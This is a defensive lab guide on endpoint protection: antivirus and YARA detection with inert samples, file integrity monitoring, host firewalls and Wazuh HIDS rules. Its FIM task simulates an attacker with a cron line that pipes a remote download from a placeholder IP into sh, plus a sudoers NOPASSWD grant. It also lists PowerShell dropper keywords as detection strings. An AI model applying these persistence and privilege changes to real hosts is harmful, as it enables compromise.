# Lab 03-01 — Endpoint Protection Technologies: HIDS, Antimalware and Host Firewalls

| Item | Value |
|---|---|
| Lab ID | `ccnacbr-lab-03-01-endpoint-protection-technologies` |
| Track / Module | Security — CCNA Cybersecurity — [03 Host-Based Analysis](../../README.md) |
| Level | 1 Fundamentals |
| Difficulty | Intermediate |
| Estimated time | 180 minutes |
| Platforms | VirtualBox, VMware Workstation, Hyper-V |
| Requirements | Ubuntu 24.04 with YARA, ClamAV, nftables, Python 3 (free); optional Wazuh OVA and Windows 11 evaluation |
| Exam mapping | CCNA Cybersecurity 200-201 v1.2 — 3.1.a, 3.1.b, 3.1.c |
| Validation status | Static review — `make_samples.py`, `mini_av.py`, `fim.py`, YARA 4.5, ClamAV 1.5 (custom DB) and `nft -c` were run here; output in section 10 is real. Wazuh and Windows parts were not run |

> Only inert samples are used: the EICAR test file and harmless files with suspicious-looking properties.

## 1. Objective

- Explain how endpoint technologies decide: **signatures** (exact hashes), **rules** (YARA, HIDS log rules) and **predictive/AI** scoring of features.
- Run a host-based intrusion detection function — **file integrity monitoring** and log rules — and read its output.
- Use antimalware/antivirus with signature databases and see what each method misses.
- Write a default-deny **host-based firewall** for Linux and Windows whose logs feed the HIDS.

**Success criteria (measurable):** the comparison table from Task 2 filled for all six samples; FIM reports exactly the four
changes made in Task 4; the nftables file passes `nft -c`; one HIDS rule written that alerts on host-firewall drop logs.

## 2. Scenario

The SOC is replacing a legacy antivirus. Before the vendor demo, the team lead wants every analyst to understand what
"signature", "rule" and "AI-based" detection really mean, what a HIDS adds, and why the host firewall still matters on a laptop
that leaves the corporate network.

## 3. Required Devices

| Device | Role | Suggested image | Free option | Qty |
|---|---|---|---|---|
| LNX1 | Linux endpoint with YARA, ClamAV, nftables, Python | Ubuntu 24.04 | Yes | 1 |
| WAZUH (optional) | HIDS manager for the rules in `configs/` | Wazuh 4.x OVA | Yes | 1 |
| CL1 (optional) | Windows endpoint for the firewall script | Windows 11 Enterprise evaluation | Yes (90 days) | 1 |

## 4. Topology

```mermaid
flowchart LR
    CL1["CL1 10.20.10.21<br/>Defender AV + Firewall"] --- N(("lab network<br/>10.20.0.0/16"))
    LNX1["LNX1 10.20.10.31<br/>YARA, ClamAV, nftables, FIM"] --- N
    N --- WZ["WAZUH 10.20.99.40<br/>HIDS manager"]
```

## 5. IP Addressing Table

| Device | Address | Notes |
|---|---|---|
| CL1 | 10.20.10.21/16 | Windows endpoint |
| LNX1 | 10.20.10.31/16 | Linux endpoint |
| WAZUH | 10.20.99.40/16 | Manager (agents connect to TCP 1514) |
| Admin subnet | 10.20.99.0/24 | Only source allowed for SSH/RDP |

## 6. VLAN Table

Not applicable — one hypervisor internal network.

## 7. Configuration Files

| File | Purpose |
|---|---|
| [scripts/make_samples.py](scripts/make_samples.py) | Six inert samples (EICAR, text, script with dropper strings, random bytes, double extension, shell script) |
| [scripts/mini_av.py](scripts/mini_av.py) | Signature, YARA and predictive verdicts side by side |
| [scripts/fim.py](scripts/fim.py) | File integrity monitor (baseline/check) |
| [configs/lab.yar](configs/lab.yar) | Two YARA rules |
| [configs/ws01-host-firewall.nft](configs/ws01-host-firewall.nft) | Linux host firewall (nftables) |
| [configs/Set-LabHostFirewall.ps1](configs/Set-LabHostFirewall.ps1) | Windows Defender Firewall baseline |
| [configs/wazuh-agent-ossec.conf](configs/wazuh-agent-ossec.conf) / [configs/local_rules.xml](configs/local_rules.xml) | HIDS agent (FIM, log collection, rootcheck) and manager rules |

## 8. Implementation Steps

**Task 1 — Samples.** `python3 scripts/make_samples.py work` and list `work/samples`. For each file, guess: would a signature
engine, a rule engine and a behaviour/ML engine flag it?

**Task 2 — Three detection methods (3.1.b).** Create a one-line hash signature and scan:

```bash
sha256sum work/samples/eicar.com | awk '{print $1":68:EICAR-test-file"}' > work/lab.hsb
python3 scripts/mini_av.py work/samples --hashes work/lab.hsb --yara configs/lab.yar
python3 scripts/mini_av.py work/samples                    # no signatures, no rules
python3 scripts/mini_av.py work/samples --threshold 0.45   # a more aggressive "AI" threshold
```

Fill a table: file × (signature, YARA, predictive) and explain each miss. Why is a hash signature useless after one byte changes?
Why can a YARA rule on `DownloadFile` also hit legitimate admin scripts? What does lowering the predictive threshold cost?

**Task 3 — A real AV engine with a custom database.** `clamscan --no-summary -d work/lab.hsb work/samples` and `yara -s configs/lab.yar work/samples`.
Compare with Task 2. (On CL1, optional: save EICAR to Downloads and read the Microsoft Defender event 1116 in
*Applications and Services Logs → Microsoft → Windows → Windows Defender → Operational*.)

**Task 4 — HIDS file integrity monitoring (3.1.a).**

```bash
mkdir -p work/etc-sim/ssh work/etc-sim/cron.d work/etc-sim/sudoers.d
echo "PermitRootLogin no" > work/etc-sim/ssh/sshd_config
echo "0 2 * * * root /usr/local/bin/backup.sh" > work/etc-sim/cron.d/backup
python3 scripts/fim.py baseline work/fim.json work/etc-sim
# the "attacker":
sed -i 's/no/yes/' work/etc-sim/ssh/sshd_config
echo "lab ALL=(ALL) NOPASSWD:ALL" > work/etc-sim/sudoers.d/zz-lab
rm work/etc-sim/cron.d/backup
echo "*/5 * * * * root curl -s http://203.0.113.50/u | sh" > work/etc-sim/cron.d/update
python3 scripts/fim.py check work/fim.json
```

Map each finding to the attacker goal (remote root login, privilege, persistence, defence evasion). Read `configs/wazuh-agent-ossec.conf`:
which directories does the real agent watch in real time, and which other HIDS functions (log analysis, rootcheck) are enabled?

**Task 5 — Host-based firewall (3.1.c).** Read `configs/ws01-host-firewall.nft` and check it: `sudo nft -c -f configs/ws01-host-firewall.nft`.
Answer: what is the default inbound policy, what does `ct state established,related accept` do, and why is the log rule rate-limited?
Optional on LNX1: load it (`sudo nft -f ...`), try SSH from a non-admin address and read `journalctl -k | grep HOSTFW-DROP`.
Optional on CL1: run `configs/Set-LabHostFirewall.ps1` as administrator and confirm with `Get-NetFirewallProfile`.

**Task 6 — Connect firewall logs to the HIDS.** Read `configs/local_rules.xml`. Explain rules 100110 (single drop), 100111 (20 drops from one
source in 60 s — a frequency rule) and 100120. Optional with Wazuh: paste a kernel log line containing `HOSTFW-DROP` into
`/var/ossec/bin/wazuh-logtest` and confirm rule 100110 matches.

**Task 7 — Compare.** One paragraph each: what HIDS, antimalware and host firewall see that a network sensor cannot, and the reverse.

## 9. Verification

| Check | Pass condition |
|---|---|
| Detection table | 6 × 3 verdicts with reasons; EICAR only by signature/YARA, dropper script by YARA, `packed.bin` only by predictive at 0.45 |
| ClamAV | `eicar.com: EICAR-test-file.UNOFFICIAL FOUND`, all others OK |
| FIM | 1 MODIFIED, 2 ADDED, 1 DELETED |
| Firewall | `nft -c` silent (exit 0); policy drop on input; SSH limited to 10.20.99.0/24 |
| HIDS rule | Frequency rule explained; optional logtest match |

## 10. Expected Output

As run here (YARA 4.5.4, ClamAV 1.5.5):

```text
$ python3 scripts/mini_av.py work/samples --hashes work/lab.hsb --yara configs/lab.yar
file               signature              yara                            predictive verdict
backup.sh          -                      -                               0.00       clean
eicar.com          EICAR-test-file        LAB_EICAR_Test_File             0.00       DETECT
invoice_tool.ps1   -                      LAB_PowerShell_Dropper_Strings  0.48       DETECT   (keywords DownloadFile,-enc,-w hidden,Start-Process)
notes.docx.exe     -                      -                               0.50       clean   (double extension; PE header)
packed.bin         -                      -                               0.45       clean   (entropy 8.00)
report.txt         -                      -                               0.00       clean

$ python3 scripts/mini_av.py work/samples --threshold 0.45 | tail -4
invoice_tool.ps1   -                      -                               0.48       DETECT   (keywords DownloadFile,-enc,-w hidden,Start-Process)
notes.docx.exe     -                      -                               0.50       DETECT   (double extension; PE header)
packed.bin         -                      -                               0.45       DETECT   (entropy 8.00)
report.txt         -                      -                               0.00       clean

$ clamscan --no-summary -d work/lab.hsb work/samples
work/samples/eicar.com: EICAR-test-file.UNOFFICIAL FOUND
work/samples/notes.docx.exe: OK
...

$ python3 scripts/fim.py check work/fim.json
ADDED     work/etc-sim/cron.d/update  mode=0o644
ADDED     work/etc-sim/sudoers.d/zz-lab  mode=0o644
DELETED   work/etc-sim/cron.d/backup
MODIFIED  work/etc-sim/ssh/sshd_config  changed: sha256, size
```

`packed.bin` is random, so its entropy (≈ 8.00) is stable but the file differs on every run. ClamAV labels signatures from a
non-official database `.UNOFFICIAL`.

## 11. Troubleshooting Scenarios

| Symptom | Cause | Fix |
|---|---|---|
| `clamscan` reports nothing for EICAR | Hash line built from a different file, or wrong format (`hash:size:name`) | Recreate `lab.hsb` from the sample; size must be 68 |
| `yara: error ... syntax error` | Edited rule missing a brace or quote | `yara configs/lab.yar /dev/null` to test the rule file alone |
| `nft -c` reports `Could not process rule` | Missing kernel module in a container | Run on a VM; syntax errors show line and column |
| Desktop AV deletes `eicar.com` from `work/` | Real AV on the lab VM doing its job | Add a lab-folder exclusion **on the lab VM only**, or run on a VM without AV |
| FIM shows every file modified | Baseline taken on another copy or paths changed | Baseline and check the same paths |

## 12. Final Solution

Reference answers: EICAR — signature and YARA; `invoice_tool.ps1` — YARA (string rule) and predictive at the lower threshold;
`notes.docx.exe` and `packed.bin` — only predictive, and only when tuned aggressively (with a false-positive risk for legitimate encrypted files);
`report.txt` and `backup.sh` — clean. A HIDS adds integrity and log context on the host; the host firewall enforces policy and logs drops
even off-network; antimalware stops known and suspicious files at execution or write time.

## 13. Lessons Learned

- Signatures are precise and brittle; rules generalise and can over-match; predictive models catch the unknown and need tuning.
- File integrity monitoring turns configuration changes into evidence — but only for watched paths.
- Host firewalls are a detection source as well as a control when drops are logged and forwarded.
- Every engine needs a test file you control: EICAR for AV, a known change for FIM, a known packet for the firewall.

## 14. Cleanup and Reset

1. `rm -rf work/` (samples, hash list, FIM database).
2. If loaded on LNX1: `sudo nft flush ruleset` (or restore the distribution default) and remove any lab AV exclusion.
3. CL1: `Get-NetFirewallRule -DisplayName 'LAB*' | Remove-NetFirewallRule`; revert the VM snapshot.
